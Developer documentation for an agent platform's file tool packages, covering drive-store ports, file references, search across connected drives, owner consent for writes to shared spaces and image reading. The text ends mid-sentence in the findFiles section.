# Agent.Files and connected drives

**Reader:** host developer and package maintainer

Contents: [the two tool packages](#the-two-tool-packages) · [the ports a store implements](#the-ports-a-store-implements) ·
[writes into an outward-visible space](#writes-into-an-outward-visible-space-0272) ·
[references and bare provider ids](#references-and-bare-provider-ids) · [findFiles](#findfiles) ·
[reading documents](#reading-documents-readdocument-readdocuments-viewdocumentpages) · [copyFiles](#copyfiles) ·
[writes on a connected drive](#writes-on-a-connected-drive-renamefile-moveitem-trashdriveitem-createfile) ·
[listeners](#listeners-a-store-registers) · [drive roots of a connection](#drive-roots-of-a-connection) ·
[where a root lies](#where-a-root-lies-0250) ·
[connections for a list](#connections-for-a-list-or-for-a-read) · [sheet ranges](#sheet-ranges) · [traps](#traps)

## The two tool packages

| Skill (package id, class) | Tools | What it is |
|---|---|---|
| `Agent.Files` (`agent.files`, `AgentFilesMCPPackage`) | `findFiles`, `listFiles`, `readDocument`, `readDocuments`, `viewDocumentPages`, `viewImages` (the model only), `copyFiles`, `showFiles`, `showImages` (pictures for the owner, `ImageGallery`) | the base of the file area: every place at once (own drive, mounted spaces, connected drives, file sources); available as soon as a drive store or a file source is installed (`isAvailable()`) |
| `Agent.Connections.Files` (`agent.connections.files`, `AgentConnectionsFilesMCPPackage`) | `createFile`, `renameFile`, `moveItem`, `trashDriveItem` | the writes on a connected drive no base tool covers, each through the connection gate |
| `Agent.Connections.Documents` (`agent.connections.documents`, `AgentConnectionsDocumentsMCPPackage`) | `readGoogleDoc`, `editGoogleDoc`, `describeSpreadsheet`, `readSheetRange`, `updateSheetRange`, `appendSheetRows`, `readSlides`, `editSlides`, `listGoogleComments`, `commentOnGoogleFile`, `replyToGoogleComment`, `resolveGoogleComment`, `createGoogleDocument` | native Google documents read structured or edited |

Both connection packages are sub-skills of the root `Agent.Connections.Overview` (with Mail, Calendar, Contacts and
Chat; `config/app/AI/Skills/Agent/Connections/`). The package skill `Agent.Files` names
`baseSubSkillCandidateNames: [Agent.Connections.Documents, Agent.Connections.Files]`: once it is loaded (preloaded,
loaded earlier or by the chat model) its candidate pass may preload those two sub-skills with their root
(skills-and-purposes skill). Its `decisionCriteria` (0.21.4) also route a fact a named file states ("laut Preisliste",
a list someone keeps as a file) to it, so the model reads that file instead of answering from a host skill's database
rows; a host skill that holds the same facts names the file case as NOT its own. Since 0.21.5 they say it outright
("Laut <named list or file>: read that file, even if records match"), and the base prompt `Agentic.md` (section "The
customer's own records") has the same rule: a document named as the source ("laut Teilnehmerliste", "according to the
price list") wins over records whose words match; the agent loads the files skill, searches with `findFiles` by the
document's name before or beside the records, and answers from the file. A host with its own `Agentic.md` copies the
paragraph. `Agent.Files` also declares `preloadOnWidgetTypes: [AttachedFiles]` (0.21.0): an owner
message with files attached loads it for that turn, and its text says to pass each attached reference straight to
`viewImages` (a picture) or `readDocument` (a document), no search, the names untrusted; an attached folder (`isFolder`,
`drive/<folderId>`) is listed with `listFiles` (`path`) or searched with `findFiles` (`in`), never read with `readDocument`; both resolve the
reference through `resolveDrivePath()`. Its text names no tool of
`Agent.Connections.Documents` (it points to that skill for Docs, Sheets and Slides), so a host that binds none of those
tools passes its skill check. One `AttachedFiles` block carries at most `AI.fileSources` `attachedFiles.maxFiles`
files (default 12, capped at `AgentFileSourceSettings::MAX_ATTACHED_FILES_CEILING` = 50; 0.21.1): the start and message routes
refuse a message with more (400, `AttachedFilesConversationWidget::requireAttachedFilesWithinLimit()`), and the
composer takes no more (`attachedFilesMax` of the web environment, `getAttachedFilesMax()` of `@mgamadeus/ddd-agents/widgets`; set both to the same number). The base tools never read a connected drive's file
with the sandbox: the sandbox does not reach a connected drive. Its pictures are looked at with `viewImages` (below),
and a deck or a script gets them through `copyFiles` into the own drive: the hint of a list with pictures of a
connected drive names both (`AgentFilesMCPPackage::buildConnectedPicturesHint()`, the copy call from
`AgentFilesMCPPackage::buildCopyIntoOwnDriveExample()`), and the sandbox refuses an `external/<id>` path with the same
route (ddd-agent-sandbox). An import on demand (the sandbox fetching the file itself) does not exist.

**Pictures of a connected drive (0.30.0).** A file of a drive store that is no file source (a connected drive's
`external/<id>`) has no `FileReference` the `files` picture store resolves. `viewImages` then reads it through the
store's `AgentDriveFileContentReader`, the reader of `readDocument`, under the same checks (for ddd-clouddrive: the
connection usable, the root released, FILES at READ or higher; the scan): `AgentFilePicturesService::readDriveFilePictureContent()`
refuses a type that names no picture, and a listed size over `maxViewedImageSourceBytes`, before a byte is read
(0.30.1; one text before and after the read: `AgentFilePicturesService::PICTURE_SOURCE_TOO_LARGE`,
`AgentFilePicturesService::buildPictureSourceTooLargeText()`), reads within
`maxViewedImageSourceBytes` and checks the bytes against it again, measures type,
size, sha256 and pixel size from the bytes, refuses more than `maxViewedImageSourcePixels` before the decode and asks
the flow rule with the target MODEL (audience PERSONAL by default: a protected hook `findAudienceOfDriveFile()`; Core's
rule lets it through, not durable). `AgentFilePicturesService::renderDriveFilePictureForModel()` renders it like every
picture of the store (pinned decoder, HEIC as JPEG, no metadata) and writes nothing to the tiers of the tool picture
store. The store's reader may keep a copy of its own: ddd-clouddrive's reader (`readForAgent()`) keeps the downloaded
bytes in the connected drive's blob store, as for `readDocument`. Its picture id is
`external/<id>:<edge>:<fp>` in the store `files`; a later model call shows it again only inside a tool call (read
again through the store with every check), otherwise it leaves the context and is looked at again with `viewImages`.
An edit file of a photo app is refused as such (`AgentFilePicturesService::buildNoPictureText()`).

**Pictures and edit files (0.30.0).** `AgentPictureFileKinds` tells pictures from the edit (sidecar) files photo apps
keep beside them (`AgentPictureFileKinds::SIDECAR_FILE_EXTENSIONS`: `.xmp`, `.aae`, …; `AgentPictureFileKinds::PICTURE_FILE_EXTENSIONS`
counts a file without a type). A list that holds edit files gets a fact line in its note
(`AgentPictureFileKinds::buildPictureCountLine()`: "Only 3 picture(s) here; 12 further file(s) .xmp are edit files of
photo apps, not photos." or "No pictures here: …"): `listFiles` as its note, `findFiles` per expanded folder hit and
for its file hits. Edit files get no batch-read hint, pictures of a connected drive the picture hint instead.

## The ports a store implements

All in `DDD\Domain\AI\Services\Drives`, collected by their tag (autoconfigured); `AgentDriveStoresService` asks them.

| Port | Tag | Required | What the tools get from it |
|---|---|---|---|
| `AgentDriveStore` | `ai.agent_drive_store` | yes | mounts of a call (`findMountsOfCall()`; a place it leaves out for this call, e.g. a connected drive set "Only for me" in a conversation others read, as `AgentDriveMounts::addOmissionNote()`), `listDriveFiles()`, `findDriveFiles()`, `saveDriveFiles()`, `findFileCards()` |
| `AgentDriveFileFinder` | `ai.agent_drive_file_finder` | for `findFiles` | one page of hits in one mount (`searchesMount()`, `findFiles()`); a store without it is left out of the search and named |
| `AgentDriveFileContentReader` | (on the store) | for the read tools | `readDriveFileContent()`: the bytes of a released version through the backend, under the call's rights |
| `AgentDriveSavePrecheck` | `ai.agent_drive_save_precheck` | no | the sources a copy would refuse anyway, before the consent question |
| `AgentDriveReferenceResolver` | `ai.agent_drive_reference_resolver` | for a reference form | `getReferencePrefix()` (`external/`), `findMountOfReference()`: the mount of the call that holds `<prefix><id>` |
| `AgentConnectionItemReferenceResolver` | (on the resolver) | for connected drives | `resolveConnectionItemReference()`: connection and provider item of a reference, so the connection tools take `external/<id>` as `itemId` |
| `AgentConnectionProviderItemResolver` | (on the resolver) | no | `findConnectionItemsOfProviderItem()`: which connected drives of the call know a bare provider id |
| `AgentDriveTransferTarget` | (on the store) | for gated targets | `handlesTransferInto()`, `transferIntoMount()`: a read-only mount whose writes a gate decides takes the WHOLE copy plan as one step behind one approval |
| `AgentDriveNamedMountFinder` | (on the store) | no | `findNamedMountOfCall()`: the mount of a space the call names by `drivespaces/<name>/` but `findMountsOfCall()` did not mount (null = not offered); see "Named mounts" below |

The prefix of a reference resolver is reserved: a path of the own drive never starts with it, and a reference is never
a registered file source. `AgentDriveStoresService::isReferenceOfResolver()` tells whether a reference is one (`<prefix><digits>`). A store's
`findFileCards()` answers a card for every reference its chat can show, a resolver's reference (`external/<id>` of a
connected drive) included when the store can show it (ddd-clouddrive from 2.27.0): `showFiles` puts only the files
answered there on the card and names the rest with their open link ("showFiles shows only what the owner's chat can
show" below). The file search widget reads a resolver's reference the card read leaves out through the viewer's
mounts and `findDriveFiles()` (skill `ddd-module-agents-widgets-specialist`, reference "File search results").

### The state of a file (`AgentDriveFile::$state`)

A store sets `$state` when the agent must know something about a file, with one of the constants of `AgentDriveFile`
(or a short text of its own for anything else, e.g. `external, read-only`):

| Constant | Value | The model reads (`AgentDriveFile::buildStateText()`, in every file line of `listFiles` and `findFiles`) |
|---|---|---|
| `AgentDriveFile::STATE_PENDING_SCAN` | `pending scan` | `pending scan, still being checked` (`AgentDriveFile::PENDING_SCAN_STATE_TEXT`) |
| `AgentDriveFile::STATE_BLOCKED` | `blocked` | `blocked by the scan, will not be available` (`AgentDriveFile::REFUSED_BY_SCAN_STATE_TEXT`) |
| `AgentDriveFile::STATE_QUARANTINED` | `quarantined` | `quarantined by the scan, will not be available` |
| `AgentDriveFile::STATE_WRITTEN_BY_THIRD_PARTY` | `written by a third party` | as it is (`FileSourcesAgentDriveStoreService` sets it for an untrusted file; its old `STATE_THIRD_PARTY` is deprecated) |
| `AgentDriveFile::STATE_UNCOMMITTED` | `uncommitted` | as it is |
| `AgentDriveFile::STATE_OWN_WEB_DOWNLOAD` | `your web download of this conversation (content from the web)` | as it is: a store that knows the conversation's own material (ddd-clouddrive) replaces `written by a third party` with it for a file a web download of this conversation stored |
| `AgentDriveFile::STATE_OWN_THIRD_PARTY_CONTENT` | `yours, made in this conversation (content written by a third party)` | as it is: other own material with content from outside (a saved mail attachment) |

A store that knows the scan refused a file reports `STATE_BLOCKED` or `STATE_QUARANTINED`, not `STATE_PENDING_SCAN`:
the model then stops waiting for it. `AgentDriveFile::isRefusedByScan()` (`AgentDriveFile::STATES_REFUSED_BY_SCAN`)
tells the two apart in code. The file card shows the raw value as its chip.
The three states whose content stays untrusted, the agent's own material included, are
`AgentDriveFile::STATES_WITH_THIRD_PARTY_CONTENT`. The own states tell the agent that it may remove such a file as its
own intermediate material (the Storage skill says so); `written by a third party` alone had read as "not mine".
The state is a text for the model, never a trust decision: whether content is wrapped as untrusted comes from the
file facts (`isContentUntrusted`) and the store, so relabelling a listed file changes nothing about how its content is
read. A store sets an own state only for a file of the calling conversation's own tree; a file of another conversation
keeps `written by a third party`.

### How a content search found a file (`matchedBy`, `matchedPassage`, `matchedPage`)

A store whose search reads the files' text (the drive service's content index: words and meaning) sets on each hit
`AgentDriveFile::$matchedBy` (`AgentDriveFile::MATCHED_BY_MEANING`, `AgentDriveFile::MATCHED_BY_WORDS`,
`AgentDriveFile::MATCHED_BY_NAME`), the passage around the hit (`AgentDriveFile::$matchedPassage`) and its page (`AgentDriveFile::$matchedPage`, PDF).
`AgentDriveFile::buildMatchLine()` appends it to the hit's line, compact: `matched by meaning, p. 3: "…"` /
`words found: "…"`, one line, at most `AgentDriveFile::MAX_MATCHED_PASSAGE_LINE_CHARACTERS`, double quotes turned
single and text-direction characters escaped (`UnsafeNameCharacters`). The passage is foreign text read as data; a
name hit or a hit without passage keeps its plain line. A store without a content index leaves the fields null.

`showFiles` of a file still `pending scan` (a PDF the agent built a moment ago) gets the platform note
`AgentFilesMCPPackage::SHOW_FILES_SCAN_PENDING_GUIDANCE_LINE`: the card fills in by itself, it is the platform's
business, the owner hears nothing of the scan (the drive store may wait for the scan itself). A file whose newest
version is above the drive's scan limit reads `AgentDriveFile::STATE_ABOVE_SCAN_LIMIT` with the store's sentence
(`AgentDriveFile::$stateNote`, `AgentDriveFile::isAboveScanLimit()`, without a note
`AgentDriveFile::ABOVE_SCAN_LIMIT_STATE_TEXT`): the version stays locked and the owner keeps the one before, so
showFiles adds `AgentFilesMCPPackage::SHOW_FILES_ABOVE_SCAN_LIMIT_GUIDANCE_LINE` — the task is not done until a
smaller file is saved.

**showFiles shows only what the owner's chat can show.** Before it writes a `DriveFiles` widget, showFiles reads each
found file's card through the store's card read, as the chat will read it (the owner's rights, the conversation's
agent space as hydration key): `AgentDriveStoresService::findFileCardsUnlessTheStoreFails()` (null when the store
failed, then nothing is known). A file without a card (a connected drive's file a store cannot show in the chat, a file
the owner may not read) is not put on the card: it gets a refused line `AgentFilesMCPPackage::SHOW_FILES_NOT_SHOWN_LINE`
(`AgentFilesMCPPackage::buildNotShownLine()`) with its open link (`AgentFilesMCPPackage::SHOW_FILES_NOT_SHOWN_OPEN_LINK_PART`), else `AgentFilesMCPPackage::SHOW_FILES_NOT_SHOWN_COPY_PART`
(copy it into the own drive). With no showable file no widget is written: the note is
`AgentFilesMCPPackage::SHOW_FILES_NONE_SHOWN_LINE`, the guidance `AgentFilesMCPPackage::SHOW_FILES_NONE_SHOWN_GUIDANCE_LINE`
(never say the files are shown); with some left out `AgentFilesMCPPackage::SHOW_FILES_SOME_NOT_SHOWN_GUIDANCE_LINE`.
A failed card read writes the widget as before and adds `AgentFilesMCPPackage::SHOW_FILES_NOT_CHECKED_LINE`. A store
answers `findFileCards()` for every reference its `findDriveFiles()` resolves that the chat can show (ddd-clouddrive
answers `external/<id>` from 2.27.0, the release paired with ddd-agents 3.3.0); a store whose card read answers nothing makes
showFiles show nothing.

Open links are named for where they open (`AgentFilesMCPPackage::buildOpenLinkTarget()`, headings
`AgentFilesMCPPackage::OPEN_LINKS_HEADING`): a file of our drive `AgentFilesMCPPackage::OPEN_LINK_TARGET_APPLICATION_SCREEN`,
a connected drive's file `AgentFilesMCPPackage::OPEN_LINK_TARGET_PROVIDER` with the mount's provider ("open in Google
Drive"; without a name `AgentFilesMCPPackage::OPEN_LINKS_UNNAMED_PROVIDER`). Before 3.3.0 a Google link was labelled
"the application's drive screen".

## Named mounts (a space the call did not mount)

`AgentDriveStoresService::resolveDrivePath($agentDriveMounts, $argument, $callProvenance)` refuses
`drivespaces/<name>/…` with "names no mounted space" only after the stores were asked: when no mount, no case-insensitive
match and no own-drive title fits, `findNamedMountOfCall($agentDriveMounts, $callProvenance, $name)` asks every store
in order; the first non-null `AgentDriveMount` (no own drive, a mount name) joins `$agentDriveMounts`, so every later
path of the same tool call (copy sources, the children of a copied folder) resolves against it, and the path resolves
there. A store that throws is logged and skipped. Without `$callProvenance` (a caller of an older signature) nothing is
asked. For a space a record has but that was never opened, or one beyond what a host mounts wholesale.

- **Who is asked:** every tool path that resolves a file argument passes the call: `listFiles`, `findFiles` `in`,
  `copyFiles` (target, sources, folder children; `AgentFileTransfersService::planTransfer()`), `showFiles`,
  `readDocument` / `readDocuments` / `viewDocumentPages`, `viewImages`, the folder expansion of `findFiles` hits. Not
  asked: a place named only by a word of a `findFiles` query (`findPlaceInQuery()`), the `drivespaces` listing (it
  shows what is mounted) and the sandbox shell (its mounts are set when the session starts).
- **Mode rules:** the store builds the mount as it builds its other mounts (title, mode, audience, outward
  visibility, its own write locks). On top, in an evaluation case's workspace (`workspaceKey` set) the package keeps
  it read-only unless the case's `writableMounts` name its mount name or space key
  (`AgentToolCallProvenance::isMountWritableInEvalWorkspace()`, `applyEvalWorkspaceModeToNamedMount()`), and the write
  tools apply `AgentDriveMount::getEffectiveWriteMode()` as for any mount (outward-visible = consent, unless the
  application decided otherwise: [next section](#writes-into-an-outward-visible-space-0272)).
- **Compatibility:** the method is a separate port, not part of `AgentDriveStore`, so a store of an older package
  keeps loading. The registry asks a store that HAS the method (`method_exists`), declared through the interface or
  not: a store that must also run beside an older ddd-agents implements the method without naming the interface.
- A subclass that overrides `resolveDrivePath()` adds the optional third parameter
  `?AgentToolCallProvenance $callProvenance = null`.

## Writes into an outward-visible space (0.27.2)

A mount whose space people outside the staff see (`AgentDriveMount::$isOutwardVisible`; ddd-clouddrive sets it for a
shared space) and whose store mode is `READ_WRITE` is written with the owner's consent by default:
`getEffectiveWriteMode()` answers `WRITE_WITH_CONSENT`, the state line reads `… · <audience> · write with consent`, and
every write tool of a store (copyFiles here, the folder and file tools of a drive module) asks the owner first.

| Setting / hook | Effect |
|---|---|
| `AI.drives.outwardWritesNeedConsent` (`config/app/AI/drives.php`, default `true`; read per key as a setting, `AgentDriveStoresService::OUTWARD_WRITES_NEED_CONSENT_SETTING`) | `false`: such a mount stays `READ_WRITE`; its writes run without a card. `isOutwardVisible` and the audience stay, so the state line reads `mount drivespaces/<name> · <audience> · rw` and the agent still knows (and says) who sees the change |
| `AgentDriveStoresService::isOutwardWriteConsentRequired(AgentDriveMount, AgentToolCallProvenance): bool` (protected; default: the setting) | the application's decision per mount or space, in a same-path subclass of the service (e.g. no consent for the spaces of one kind, consent for all others) |

`AgentDriveStoresService::findMountsOfCall()` and `findNamedMountOfCall()` ask the hook for every `READ_WRITE` mount
with `isOutwardVisible` (`applyOutwardWriteConsentDecision()`) and store the answer on the mount
(`AgentDriveMount::$isOutwardWriteConsentRequired`); `getEffectiveWriteMode()` reads it. **A decision the store made
itself is kept:** a store that sets `isOutwardWriteConsentRequired` (true or false) on its mount is never overwritten
by the setting or the hook, which only fill a mount the store left null. A connected-drive place at `SEND_BY_RULE`
(writes go through the connection's gate without a yes) is mounted with `false`, so the model reads `rw`, not "write
with consent" (before, the setting's default `true` replaced it). Not decided (null, a mount a store built and used
without the registry) asks, as before. Unaffected: an explicit `WRITE_WITH_CONSENT` mode of a
mount, `READ_ONLY` mounts, and the writes into connected (external) drives — their mount follows the place's FILES
level and every write goes through the connection's levels and gate (`AgentDriveTransferTarget`, `Agent.Connections.Files`).

The consequence line of such a write for the owner's step is a text key:
`AgentDriveMount::buildWriteConsentConsequenceLine()` gives `OwnerConsentStepTexts::DRIVE_WRITE_AUDIENCE_CONSEQUENCE_LINE_MESSAGE`
(`people of that space (%audience%) see the change`) or, without an audience,
`OwnerConsentStepTexts::DRIVE_WRITE_CONSEQUENCE_LINE_MESSAGE`; the
English line is the one drive stores wrote before, so a step stored before the change still runs on its click. A
store's write tool passes it to `OwnerConsentRequest::forAction()` instead of a free English line (decisions-and-guards
skill › owner-consent.md, "The lines of a step as text keys").

## References and bare provider ids

Every file tool takes a path of the own drive, `drivespaces/<name>/…`, `drive/<id>`, a file source reference
(`<source>/<id>`) or a resolver's reference (`external/<id>`). A reference survives a rename, a path does not; the
answers of `findFiles` and `listFiles` print references for that reason.

The connection tools resolve their `itemId` in `AgentConnectionsDriveToolsTrait::resolveItemReference()`:

1. digits only → `external/<digits>` (a provider id is never digits only); a resolver's prefix before a provider id
   (`external/1AbC…`, written after a listing of the connection showed the id) → that bare id
   (`AgentDriveStoresService::findProviderItemIdBehindReferencePrefix()`, step 3);
2. a reference or a `drivespaces/…` path → `AgentDriveStoresService::resolveConnectionItemReference()`; the reference
   names the connection, a different `connection` argument yields to it; unknown → refused with the two accepted forms;
3. anything else is a bare provider id (`1ShE…`): without `connection`, `resolveConnectionOfProviderItem()` asks every
   `AgentConnectionProviderItemResolver`. One connected drive knows it → its connection is taken; several →
   `AgentConnectionRefusedException` naming each reference (`AgentConnectionItemReferences::describeReferences()`);
   none → the normal connection choice (the default, or the only one).

## findFiles

`AgentDriveFindService::findAcrossMounts()` searches the selected mounts PLACE BY PLACE. A place is our drive (the own
drive and every space of ours, `AgentDriveFindResultSet::PLACE_KEY_OWN`) or one connected root (its mount path);
`AgentDriveFindService::findPlaceKeyOfMount()` decides. Places are independent: each answers its own result set
(`AgentDriveFindResultSet`, the sets in `AgentDriveFindAnswer::$resultSets`, an `AgentDriveFindResultSets`): its heading
(`name`, `mountPath`, `placeLine`), its hits cut at the limit (`limit` applies per place), `hitCount`, `hasMore`, its own
`continuation`, `status` (`STATUS_SEARCHED` or `STATUS_TIMED_OUT`), `isCutByDeadline` and its `notes`. There is no
merged list, no common limit and no combined continuation: `AgentDriveFindAnswer::$continuation` is set only when the
answer has exactly one place. Each place is merged on its own (`mergeMountFindOutcomesPerPlace()` runs
`mergeMountFindOutcomes()` per place, `buildResultSetOfPlace()`), its mounts in order under their place lines
(`AgentDrivePlaceLine`). The answer's lines are the sets one after another (`buildLinesOfResultSets()`): a heading
`## Place n of m: <place> · <n hits, more exist, total unknown (continuation of this place only: f…)>` (`RESULT_SET_HEADING`,
`RESULT_SET_MORE_STATE`, with a total `RESULT_SET_MORE_WITH_TOTAL_STATE` ("Totals per place" below), `RESULT_SET_DONE_STATE`, `RESULT_SET_TIMED_OUT_STATE`), then the place's identity lines as
`###` and its hits; the lines of a set are `AgentDriveFindResultSet::getLlmLines()` (never serialised). A continuation
holds the mounts of its place only, so it pages THAT place: the other places are not asked (the answer has that one
set) and never change. A place without a finder, a filter a store could not apply, a refused place and a place not
(completely) searched in time are named in the answer, never dropped; a place that missed the deadline is a set of its
own with `STATUS_TIMED_OUT` and a continuation that searches it again, the others stand. `CUT_AT_LIMIT_NOTE` stays out
of the answer (the set says "more exist"); `OUR_DRIVE_PLACE_NAME` names our drive when it holds several spaces. A place searched without a hit worth showing is no refused place: its finder answers an empty
result with `AgentDriveFindResult::$nothingFoundNote` (e.g. `1 weak hit left out`) instead of throwing, and the answer
names it "searched, nothing found (…)" (`AgentDriveFindService::NOTHING_FOUND_NOTE`; in `searchedPlaces` with 0 hits,
never a skipped place `REASON_KIND_REFUSED`, which stays for a finder that throws).

**Totals per place.** A finder that knows how many hits the whole place holds over every page sets
`AgentDriveFindResult::$totalHitCount` (and `AgentDriveFindResult::$isTotalHitCountAtLeast` for a lower bound); null = it cannot tell (a
connected provider without a total). `applyTotalHitCountOfPlace()` sums the totals of a place's mounts into
`AgentDriveFindResultSet::$totalHitCount` / `AgentDriveFindResultSet::$isTotalHitCountAtLeast` only when every searched mount told one and none
missed the deadline. The heading then reads `2 of 352 hits, more exist (…)` (`AgentDriveFindService::RESULT_SET_MORE_WITH_TOTAL_STATE`,
`AgentDriveFindService::RESULT_SET_TOTAL_AT_LEAST`: `2 of at least 500 hits`), else `100 hits, more exist, total unknown (…)`
(`RESULT_SET_MORE_STATE`); the platform note of a cut answer adds `AgentDriveFindMcpResponseDto::COUNT_HITS_GUIDANCE_LINE`
(never page to count; say "more than N"). The drive service of the package mgamadeus/ddd-clouddrive answers place counts on
request (`placeCounts`); its finder fills the total once it asks for them.

**Places left out by `sources` / `spaces`.** `findFiles` restricted by `sources` or `spaces` (no `in`, no continuation)
names the mounted places it did not search: `AgentDriveFindService::addNotSearchedPlaces()` adds
`AgentDriveFindService::NOT_SEARCHED_PLACES_NOTE` ("Not searched (left out by `sources`/`spaces`): Google Drive (drivespaces/google-drive).",
the names from `AgentDriveFindService::buildNotSearchedPlaceNames()`: `our drive` (`AgentDriveFindService::NOT_SEARCHED_OUR_DRIVE_NAME`) when no mount of ours was searched, each connected root as
`<title> (<path>)`) to the result, and to the platform note `AgentDriveFindService::NOT_SEARCHED_NOTHING_FOUND_GUIDANCE_LINE` (no hit: search
every place before telling the owner nothing was found) or `AgentDriveFindService::NOT_SEARCHED_WITH_HITS_GUIDANCE_LINE` (hits: say which
places were searched). A search over every place names nothing.

- **One mount:** its finder (`AgentDriveFileFinder::findFiles()`) is asked directly, no deadline, no Argus layer.
- **Several mounts — side by side through Argus** (`findInMountsSideBySide()`): a store whose search of a mount is ONE
  HTTP request offers it through the optional tagged port `AgentDriveMountSearchLoader`
  (`AgentDriveStoresService::findMountSearchLoaderOfMount()`; `buildMountSearch()` → `AgentDriveMountSearch`). Those
  requests go out together through the Argus container `ArgusAgentDriveMountSearches` (children
  `ArgusAgentDriveMountSearch`: external call, private transport, never cached) with `sendArgusLoadRequests()`; while
  they travel, the mounts without a prepared request (a connected Google Drive, walked over the provider's API) are
  searched in this process one after the other. Then `receiveArgusLoadResponses()` with the deadline (pending calls
  are cancelled), `acceptMountSearchAnswers()` once per loader, `completeMountSearch()` per mount. Every mount is asked
  for the whole limit of its place (`limit` plus the hits of its page already shown); the merge cuts per place at
  `limit`, the mounts of our drive in mount order (`mergeMountFindOutcomesPerPlace()`), never across places.
- **Where the time of a call goes** (2.27.1): `AgentDriveFindAnswer::$searchTimings`, stage;dur=<ms> entries joined by commas
  (`AgentDriveFindAnswer::addSearchTiming()`, `AgentDriveFindAnswer::addSearchTimingMilliseconds()`,
  `AgentDriveFindAnswer::addStoreSearchTimings()`): `mounts`, `places` (the sources and `in` resolved), `search`, then
  `search`'s own stages, which add up to it: `search-continuation` (a continuation read back), over several mounts
  `search-prepare` (the stores build their requests: plans, a grouped request), `search-send` (the Argus requests
  written), `search-inProcess` (the mounts searched in this process; one mount alone: its whole search),
  `search-wait` (the Argus answers awaited until the deadline), `search-answers` (each loader reads its answers,
  `acceptMountSearchAnswers()`: a store's joint rerank, its searches again after a refused answer),
  `search-complete` (each mount's result built, `completeMountSearch()`, quick answers after the deadline included),
  then `search-merge` and `search-shortContinuations` (`AgentDriveMountFindOutcomes::$stageTimings`,
  `AgentDriveMountFindOutcomes::addStageTiming()`). Inside them, as details that do not add to the sum, a store's
  stages per searched mount `search-place<n>-<stage>` (n counts the searched mounts in order;
  `AgentDriveFindResult::$searchTimings`, filled by a store that measures, e.g. the drive's `plan`, `search`,
  `prefetch`, `rerank`, `nodeReads`, `files`). Then `actionLines` (the first page of a single hit included),
  `skippedDrives`, `fileSearch`, `total`. Kept with the stored search (`AgentFileSearchResult::$searchTimings`)
  and logged at level info with the setting `AI.drives.findFiles.logTimings`
  (`AgentFilesMCPPackage::SETTING_LOG_FIND_FILES_TIMINGS`, default false; `AgentFilesMCPPackage::logSearchTimings()`).
  The block's renders check (`isFileSearchBlockRenderedForCall()`) runs only when there is a block (hits and a tool
  call id).
- **Read by a person only:** a call with `AgentToolCallProvenance::$isReadByPersonOnly` (the file search widget's
  "Search again" and next page of a place) reads no first page and sets `AgentDriveFindRequest::$isReadByPersonOnly`
  for the stores, which leave out the work only a model's answer needs (the drive's model rerank). A direct call of an
  MCP client does not carry it: a model reads that answer.
- **Deadline:** setting `AI.drives.findFiles.mountDeadlineSeconds` (default 8, `AgentDriveFindService::getMountDeadlineSeconds()`),
  one deadline from the start for every mount; `AgentDriveFindRequest::$searchDeadlineHr` tells an in-process finder.
  The connected drive's walk stops cooperatively (`AgentConnectionDriveScopeService::setSearchDeadlineHr()`, checked
  between provider reads; `AgentConnectionDriveItems::$isCutByDeadline`) and answers its hits with a continuation
  (`AgentDriveFindResult::$isCutByDeadline` → note `CUT_BY_DEADLINE_NOTE`). A mount that did not answer
  (`AgentDriveMountFindOutcome::$isTimedOut`) is named (`TIMED_OUT_NOTE`, skipped place `REASON_KIND_TIMED_OUT`,
  guidance `DEADLINE_GUIDANCE_LINE`); its place answers a set `STATUS_TIMED_OUT` whose continuation asks it again from
  where it stood; the other places' sets return as they are. A loader that also implements
  `AgentDriveTimedOutMountSearchCompleter` (2.26.1) is asked first for a quick answer of such a mount
  (`completeTimedOutMountSearch()`, called after the deadline through `AgentDriveFindService::completeTimedOutMountSearch()`;
  e.g. the drive's search by name when its content search is slow): a result it gives stands in for the search and
  carries `AgentDriveFindResult::$partialReason` (`AgentDriveFindResult::PARTIAL_REASON_NAMES_ONLY`, or
  `AgentDriveFindResult::PARTIAL_REASON_PASSAGES_NOT_LOADED` for hits that came without their passages;
  `AgentDriveFindResult::PARTIAL_REASONS`). Such a place is SEARCHED, never timed out: the answer names the missing part
  (`AgentDriveFindService::PARTIAL_NOTES_BY_REASON`, guidance `AgentDriveFindService::PARTIAL_GUIDANCE_LINE`: the same
  search again does not help) instead of offering the continuation as the remedy, and its set carries
  `AgentDriveFindResultSet::$partialReason` (the widget shows "passages not loaded in time" / "found by name only,
  content not searched in time"). Null (no quick answer, or it failed too) keeps the place timed out with its
  continuation: then the place was unreachable, and the same search may help.
  An answer that arrived while an in-process search ran is still read (`ARGUS_RECEIVE_GRACE_SECONDS`). A loader that
  also implements `AgentDriveGroupedMountSearchLoader` gets the first page of two or more of its mounts as ONE request
  (`buildGroupedMountSearch()` over the mounts `isGroupableMount()` accepts, `AgentDriveFindService::addGroupedMountSearches()`, Argus key
  `GROUPED_SEARCH_KEY_PREFIX` + the loader's object id); every mount of the group is completed from that answer
  (`completeMountSearch()` with the group's search). A continued page is grouped too when the loader has the optional
  public method `isGroupableContinuation(string $continuation): bool` and answers true
  (`AgentDriveFindService::isGroupableContinuation()`): the mounts that continue from the same continuation go out as
  one request with it (Argus key with a hash of the continuation); other continued pages go per mount. The mounts
  searched in this process (connected drives) run side by side (`AgentDriveFindService::findInProcessMountsSideBySide()`):
  each in a fiber of `AgentDriveParallelSearchesService` (`runSideBySide()`); a request of the Google Drive client
  (`GoogleDriveAgentConnectionAdapterTrait::withParallelSearchTransport()`, `buildFiberAwareHandler()`) suspends the
  fiber and the requests of all of them go out as ONE Argus round per step (lock-step; within a root the steps stay in
  order). The walk of a connected drive checks the one deadline before every provider round trip (first page and every
  parent read included) and answers what it found as partial, continuing at the item where it stopped
  (`AgentConnectionDriveItems::$continuationTokensBeforeItems` per item, for a store that stops at the deadline while
  working through the hits); a root still waiting at the deadline is timed out. The searches in this process start
  while the prepared requests travel: requests with a body are given `ARGUS_REQUEST_WRITE_SECONDS` to be written,
  bodiless ones (a GET search, which the transport counts as written only when its answer starts) only
  `ARGUS_BODILESS_REQUEST_WRITE_SECONDS` (`findArgusRequestWriteSeconds()`); before, our drive's GET held the connected
  roots back for a whole round trip.
- **The roots of one connection, one provider search** (optional port `AgentDriveGroupedFileFinder`, extends
  `AgentDriveFileFinder`: `findGroupKeyOfMount()`, `findFilesInMounts()` answering `AgentDriveFindResults`,
  `findByMountKey()`): the first pages of two or more in-process mounts with the same group key run as ONE search in
  one fiber (`AgentDriveFindService::groupInProcessOutcomes()`, `searchMountGroupInThisProcess()`,
  `AgentDriveInProcessGroupedMountSearch`, key `GROUPED_SEARCH_KEY_PREFIX`); each mount still gets its own result (a
